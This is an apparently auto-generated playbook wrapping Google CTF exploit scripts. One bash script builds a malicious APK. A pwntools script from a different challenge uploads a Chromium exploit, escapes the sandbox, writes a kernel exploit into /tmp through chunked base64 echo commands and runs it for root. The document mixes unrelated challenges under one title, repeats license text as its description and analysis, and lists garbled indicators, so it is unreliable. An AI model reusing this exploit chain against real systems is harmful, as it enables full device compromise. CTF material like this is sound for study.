# make exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-92D250121F9C9E04`
> Repository: google/google-ctf
> Original path: 2020/quals/pwn-app-ads/app/make-exploit.sh
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2020/quals/pwn-app-ads/app/make-exploit.sh
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2020
**Difficulty:** 

## Description

!/bin/bash Copyright 2020 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Generates the exploit APK file by extracting the ads-impl.apk from the app-release.apk in the attachments directory. Build the exploit.

## Concept

!/bin/bash Copyright 2020 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Generates the exploit APK file by extracting the ads-impl.apk from the app-release.apk in the attachments directory. Build the exploit.

## Objective

Use the documented upload exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- make exploit
- miscellaneous
- Express
- Apache
- upload exploit
- Python

## Tools

file, python, pwntools

## Phases

### analysis: Review the documented script

!/bin/bash Copyright 2020 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Generates the exploit APK file by extracting the ads-impl.apk from the app-release.apk in the attachments directory. Build the exploit.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: make exploit

Run the documented make exploit script with challenge-specific values.

```bash
#!/bin/bash
# Copyright 2020 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#      http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

# Generates the exploit APK file by extracting the ads-impl.apk from the
# app-release.apk in the attachments directory.

set -e

# Build the exploit.
./gradlew :exploit:assembleDebug

tmp=$(mktemp -d)

unzip ./exploit/build/outputs/apk/debug/exploit-debug.apk classes.dex -d "$tmp"
unzip ../attachments/app-release.apk assets/ads-impl.apk -d "$tmp"
./janusify/janusify.py \
  "$tmp/classes.dex" \
  "$tmp/assets/ads-impl.apk" \
  ./exploit.apk

rm -Rf "$tmp"
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

Copyright 2020 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. r = process(['python3', './run_qemu.py'])

**Expected:** The script's inputs and assumptions match the target.

### exploitation: upload exploit

Run the documented upload exploit script with challenge-specific values.

```python
# Copyright 2020 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

from pwn import *
import sys

with open('chromium_exploit.html', 'rb') as f:
  data = b64e(f.read())

with open('kernel_exploit.gz', 'rb') as f:
  kdata = f.read()

# r = process(['python3', './run_qemu.py'])
r = remote('localhost', int(sys.argv[1]))

with log.progress('Uploading Chromium exploit'):
  r.sendlineafter('How many bytes is your base64-encoded exploit?', str(len(data)))
  r.sendline(data)
  r.recvuntil("Booting from ROM")

with log.progress('Waiting for VM to boot...'):
  r.recvuntil('DevTools listening')

with log.progress('Exploiting renderer...'):
  r.recvuntil('Got Mojo')

with log.progress('Escaping sandbox...'):
  r.recvuntil('Launching shell')

chunk_size = 128
with log.progress('Uploading kernel exploit...') as p:
  for i in range(0, len(kdata), chunk_size):
    c = b64e(kdata[i:i+chunk_size])
    r.sendlineafter('$', 'echo %s | base64 -d >> /tmp/pwn.gz' % c)
    p.status(f'{100 * i // len(kdata)}%')

with log.progress('Getting root....') as p:
  r.sendlineafter('$ ', 'cd /tmp')
  r.sendlineafter('$ ', 'gunzip pwn.gz')
  r.sendlineafter('$ ', 'chmod +x pwn')
  r.sendlineafter('$ ', './pwn')

r.sendlineafter('$ ', 'cat flag')

r.recvline()
print(r.recvregex(r'<REDACTED_FLAG>'))
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `google/google-ctf`
- Path: `2020/quals/pwn-app-ads/app/make-exploit.sh`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2020/quals/pwn-app-ads/app/make-exploit.sh
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2021/quals/pwn-fullchain/challenge/upload_exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
